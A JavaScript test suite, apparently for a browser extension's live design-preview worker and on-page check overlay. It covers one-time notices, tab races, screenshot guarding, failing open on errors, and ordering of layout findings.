    await w.notice(front, { designer: 'none', origin: 'http://localhost:3000' });
    assert.deepEqual(w.told.at(-1), [7, 'doc-7', { notice: null }], 'Loop’s word on another app’s designer isn’t said here');
    await w.notice(front, { designer: 'none', origin: 'http://localhost:5173' });
    assert.deepEqual(w.told.at(-1), [7, 'doc-7', { notice: { designer: 'none', origin: 'http://localhost:5173' } }]);
    // A clear that overtakes a notice still on its way is the last word.
    const slow = w.notice(front, { loop: 'update' });
    await w.notice(front, null);
    await slow;
    assert.deepEqual(w.told.at(-1), [7, 'doc-7', { notice: null }]);
  });

  it('shows the Loop install notice at most once across origins and browser restarts, and only marks it once acknowledged', async () => {
    const local = {};
    // A failed delivery does not burn the one-time notice.
    const dropped = await liveWorker({ local, ack: null });
    await dropped.notice({ tabId: 7, docId: 'doc-7' }, { loop: 'absent' });
    assert.equal(local.liveLoopAbsentSeen, undefined, 'unacknowledged delivery does not persist seen');

    // A clear overtaking the notice before delivery also does not burn it.
    const cleared = await liveWorker({ local });
    const raced = cleared.notice({ tabId: 7, docId: 'doc-7' }, { loop: 'absent' });
    await cleared.notice({ tabId: 7, docId: 'doc-7' }, null);
    await raced;
    assert.equal(local.liveLoopAbsentSeen, undefined, 'superseded absent notice does not persist seen');

    // First acknowledged delivery shows once and persists across origins and restarts, including overlapping calls on the same document.
    const first = await liveWorker({ local });
    await Promise.all([
      first.notice({ tabId: 7, docId: 'doc-7' }, { loop: 'absent' }),
      first.notice({ tabId: 7, docId: 'doc-7' }, { loop: 'absent' }),
      first.notice({ tabId: 8, docId: 'doc-8' }, { loop: 'absent' }),
    ]);
    assert.deepEqual(first.told, [[7, 'doc-7', { notice: { loop: 'absent' } }]], 'overlapping same-document and cross-document absent notices deliver once without cancelling');
    assert.equal(local.liveLoopAbsentSeen, true);

    // Another localhost origin without clicking Close: no injection, no notice.
    first.tabs.url = 'http://localhost:3000/';
    await first.notice({ tabId: 9, docId: 'doc-9' }, { loop: 'absent' });
    assert.equal(first.told.length, 1);

    // Next Chrome launch (fresh worker sharing chrome.storage.local): zero injection, zero notice.
    const relaunched = await liveWorker({ local });
    await relaunched.notice({ tabId: 10, docId: 'doc-10' }, { loop: 'absent' });
    assert.deepEqual([relaunched.scripts, relaunched.told], [[], []]);

    // Dev server-mismatch notice (`found`) is unaffected by the one-time install marker.
    await relaunched.notice({ tabId: 10, docId: 'doc-10' }, { loop: 'absent', found: 'staging' });
    assert.deepEqual(relaunched.told, [[10, 'doc-10', { notice: { loop: 'absent', found: 'staging' } }]]);
  });

  it('keeps each tab right when Live starts in one while another navigates', async () => {
    const w = await liveWorker();
    w.start(8);
    await wait();
    w.start(7);
    w.navigate(8);
    await wait();
    const [seven, eight] = [w.connect(pillIn(7)), w.connect(pillIn(8))];
    seven.send(draw);
    eight.send(draw);
    await wait();
    assert.deepEqual([seven.posted.at(-1), eight.posted.at(-1)], [{ draw: 1, done: true }, { draw: 1, failed: 'failed' }]);
  });

  it('never asks for variants when Stop comes while the account is checked', async () => {
    const w = await liveWorker();
    w.start(7);
    await wait();
    let release;
    w.account.hold = new Promise((resolve) => { release = resolve; });
    const pill = w.connect(pillIn(7));
    pill.send(draw);
    pill.send({ stop: true });
    release();
    await wait();
    assert.deepEqual([w.requests, pill.posted], [[], []]);
  });

  it('pictures the tab for Compare only while it is the window’s active tab before and after capture', async () => {
    const w = await liveWorker();
    w.start(7);
    await wait();
    const pill = w.connect(pillIn(7));
    w.tabs.active = false;
    pill.send({ snap: true });
    await wait();
    w.tabs.active = true;
    pill.send({ snap: true });
    await wait();
    // Switching tabs mid-capture discards the screenshot so another tab's pixels are never returned.
    w.tabs.onCapture = () => { w.tabs.active = false; };
    pill.send({ snap: { id: 1 } });
    await wait();
    // Switching away and back via tabs.onActivated between check and capture also discards the screenshot.
    w.tabs.active = true;
    w.tabs.onCapture = () => { for (const fn of w.tabs.activated) fn({ windowId: 1, tabId: 99 }); };
    pill.send({ snap: { id: 2 } });
    await wait();
    assert.deepEqual(
      [pill.posted, w.tabs.captured],
      [[{ snap: null }, { snap: 'data:image/png;base64,AAAA' }, { snap: null, snapId: 1 }, { snap: null, snapId: 2 }], 3],
    );
  });

  it('preserves sight flag on variant stream, rejects variant-check when sight is off, and forwards variant-check and voice-element requests (failing open on errors)', async () => {
    const w = await liveWorker({
      liveAnswer: (path) => {
        if (path === '/live/variants') return new Response('{"pick":"p1","sight":true}\n{"done":true}\n', { status: 200 });
        if (path === '/live/variant-check') return new Response(JSON.stringify({ drop: true, reason: 'broken' }), { status: 200 });
        if (path === '/live/voice-element') return new Response(JSON.stringify({ ref: 'e2', confidence: 0.94 }), { status: 200 });
        return new Response('err', { status: 500 });
      },
    });
    await w.start(7);
    const pill = w.connect(pillIn(7));
    // Before sight is enabled for draw 1, checkVariant is dropped locally without calling the server.
    pill.send({ checkVariant: { draw: 99, index: 0, action: 'bolder', variantImage: { mediaType: 'image/jpeg', dataBase64: 'AAAA' } } });
    await wait();
    assert.deepEqual(w.requests, []);
    assert.deepEqual(pill.posted[0], { variantCheck: { draw: 99, index: 0, drop: false, reason: 'ok' } });

    pill.send(draw);
    await wait();
    assert.deepEqual(pill.posted[1], { draw: 1, pick: 'p1', sight: true });

    pill.send({ checkVariant: { draw: 1, index: 0, action: 'bolder', variantImage: { mediaType: 'image/jpeg', dataBase64: 'AAAA' } } });
    pill.send({ voiceElement: { id: 9, phrase: 'second card button', elements: [{ ref: 'e1', role: 'button', label: 'Start' }, { ref: 'e2', role: 'button', label: 'Upgrade' }] } });
    await wait();
    assert.deepEqual(w.requests, ['/live/variants', '/live/variant-check', '/live/voice-element']);
    assert.deepEqual(pill.posted.slice(-2), [
      { variantCheck: { draw: 1, index: 0, drop: true, reason: 'broken' } },
      { voiceElement: { id: 9, ref: 'e2', confidence: 0.94 } },
    ]);

    // Network/server errors fail open without emitting draw failures.
    const broken = await liveWorker({
      liveAnswer: (path) => (path === '/live/variants'
        ? new Response('{"pick":"p2","sight":true}\n{"done":true}\n', { status: 200 })
        : new Response('down', { status: 503 })),
    });
    await broken.start(7);
    const p2 = broken.connect(pillIn(7));
    p2.send({ draw: { id: 2, action: 'bolder', ask: '', pick: draw.draw.pick } });
    await wait();
    p2.send({ checkVariant: { draw: 2, index: 1, action: 'bolder', variantImage: { mediaType: 'image/jpeg', dataBase64: 'AAAA' } } });
    p2.send({ voiceElement: { id: 3, phrase: 'hero', elements: [{ ref: 'e1', role: 'section', label: 'Hero' }] } });
    await wait();
    assert.deepEqual(p2.posted.slice(-2), [
      { variantCheck: { draw: 2, index: 1, drop: false, reason: 'ok' } },
      { voiceElement: { id: 3, ref: null, confidence: 0 } },
    ]);

    // Stopping mid-voice-request still resolves the caller with a null result.
    let releaseVoice;
    const cancelling = await liveWorker({
      liveAnswer: () => new Promise((resolve) => { releaseVoice = () => resolve(new Response(JSON.stringify({ ref: 'e1', confidence: 0.9 }), { status: 200 })); }),
    });
    await cancelling.start(7);
    const p3 = cancelling.connect(pillIn(7));
    p3.send({ voiceElement: { id: 4, phrase: 'hero', elements: [{ ref: 'e1', role: 'section', label: 'Hero' }] } });
    await wait();
    p3.send({ stop: true });
    releaseVoice?.();
    await wait();
    assert.deepEqual(p3.posted, [{ voiceElement: { id: 4, ref: null, confidence: 0 } }]);

    // Revoking sight while a variant-check upload is in flight aborts its AbortSignal immediately.
    let sightSignal = null;
    const revoking = await liveWorker({
      liveAnswer: (path, _body, signal) => {
        if (path === '/live/variants') return new Response('{"pick":"p3","sight":true}\n{"done":true}\n', { status: 200 });
        sightSignal = signal;
        return new Promise((_resolve, reject) => { signal?.addEventListener('abort', () => reject(new Error('aborted'))); });
      },
    });
    await revoking.start(7);
    const p4 = revoking.connect(pillIn(7));
    p4.send({ draw: { id: 5, action: 'bolder', ask: '', pick: draw.draw.pick } });
    await wait();
    p4.send({ checkVariant: { draw: 5, index: 0, action: 'bolder', variantImage: { mediaType: 'image/jpeg', dataBase64: 'AAAA' } } });
    await wait();
    assert.equal(sightSignal?.aborted, false);
    p4.send({ sightOff: 5 });
    await wait();
    assert.equal(sightSignal?.aborted, true, 'revoking sight aborts in-flight variant-check uploads');
  });
});

// Check (REN-3110): content/align-overlay.js puts the three instruments' findings in one list in page order, where their
// elements can be measured, keeps the page quiet, and spotlights a row's element on focus. Scoped to a pick (REN-3145),
// a detector rule counts only its elements inside the pick.
describe('Check list on the page', () => {
  const CHECK_PAGE = `<!doctype html><html><body style="margin:0;font:16px sans-serif">
    <header id="top" style="height:60px"><svg class="mark" width="28" height="28"></svg> Helios</header>
    <section class="hero" style="height:300px"><p class="eyebrow">Production</p><h1>Trace every request</h1></section>
    <section class="cards" style="display:flex;gap:16px"><p class="eyebrow">Ingest</p><p class="eyebrow">Diagnose</p></section>
  </body></html>`;
  let check;
  before(async () => {
    check = await browser.newPage();
    await check.setViewport({ width: 1024, height: 700 });
    await check.setRequestInterception(true);
    check.on('request', (r) => (r.url().startsWith('http://app.test/') ? r.respond({ status: 200, contentType: 'text/html', body: CHECK_PAGE }) : r.abort()));
    await check.goto('http://app.test/');
    await check.addScriptTag({ content: source('content/align-overlay.js') });
  });
  after(async () => check?.close());

  const found = {
    detector: [
      { selector: '.cards .eyebrow:nth-child(2)', findings: [{ type: 'eyebrow', name: 'Label above a heading', detail: '' }] },
      { selector: '.hero .eyebrow', findings: [{ type: 'eyebrow', name: 'Label above a heading', detail: '' }] },
      { selector: 'body', isPageLevel: true, findings: [{ type: 'flat', name: 'One flat color', detail: '' }] },
    ],
    align: [{ check: 'align.top', summary: 'Card top is 6px above the heading.', subject: { label: 'cards', selector: '.cards', box: { x: 0, y: 360, w: 1024, h: 40 } }, anchor: { box: { x: 0, y: 366, w: 400, h: 30 } }, fix: { selector: '.cards', px: 6, direction: 'down' } }],
    optical: [{ check: 'optical.icon-text', summary: 'Logo mark sits 2px above the name.', subject: { label: 'mark', selector: 'svg.mark', box: { x: 0, y: 0, w: 28, h: 28 } }, fix: { px: 2, direction: 'down' } }],
  };

  it('numbers one list in page order: a rule once, at its first element; a miss each; the whole page last', async () => {
    const { rows } = await check.evaluate((f) => globalThis.__impeccableAlign.showCheck(f), found);
    assert.deepEqual(rows.map(({ n, kind, what, fix, where }) => [n, kind, what, fix, where]), [
      [1, 'optical', 'Icon sits off its text', '2px ↓', 'svg.mark'],
      [2, 'design', 'Label above a heading', '', '.hero .eyebrow and 1 more'],
      [3, 'alignment', 'Top edge is off', '6px ↓', '.cards'],
      [4, 'design', 'One flat color', '', 'body'],
    ]);
    // Quiet at rest: no marks drawn until a row is focused.
    assert.equal(await check.evaluate(() => document.querySelector('.impeccable-align') !== null), true);
  });

  it('keeps only the rules with an element inside a pick', async () => {
    const { rows } = await check.evaluate((f) => globalThis.__impeccableAlign.showCheck({ detector: f.detector }, '.cards'), found);
    assert.deepEqual(rows.map((r) => [r.n, r.what, r.where]), [[1, 'Label above a heading', '.cards .eyebrow:nth-child(2)']]);
    assert.deepEqual(await check.evaluate(() => globalThis.__impeccableAlign.showCheck({}, '.missing')), { rows: [], gone: true }, 'a pick no longer on the page checks nothing');
  });

  // Catches (REN-3145, Paul's Loop answer 01a25907) a pick's design rows guessed from a folded list: with every element
  // of a rule listed (the core's unfoldRepeats), the pick gets exactly the rule's elements inside it, and one outside
  // speaks for nothing in it.
  it('reads inside or outside the pick from every element of a rule', async () => {
    const pair = (selector) => ({ selector, findings: [{ type: 'low-contrast', name: 'Low contrast text', detail: '3.1:1' }] });
    const outside = { detector: [pair('.hero h1'), pair('.hero p')] };
    assert.deepEqual(await check.evaluate((f) => globalThis.__impeccableAlign.showCheck(f, '.cards'), outside), { rows: [] });
    const { rows } = await check.evaluate((f) => globalThis.__impeccableAlign.showCheck(f, '.cards'), { detector: [...outside.detector, pair('.cards .eyebrow:nth-child(2)')] });
    assert.deepEqual(rows.map((r) => [r.n, r.kind, r.what, r.where]), [[1, 'design', 'Low contrast text', '.cards .eyebrow:nth-child(2)']]);
  });
});
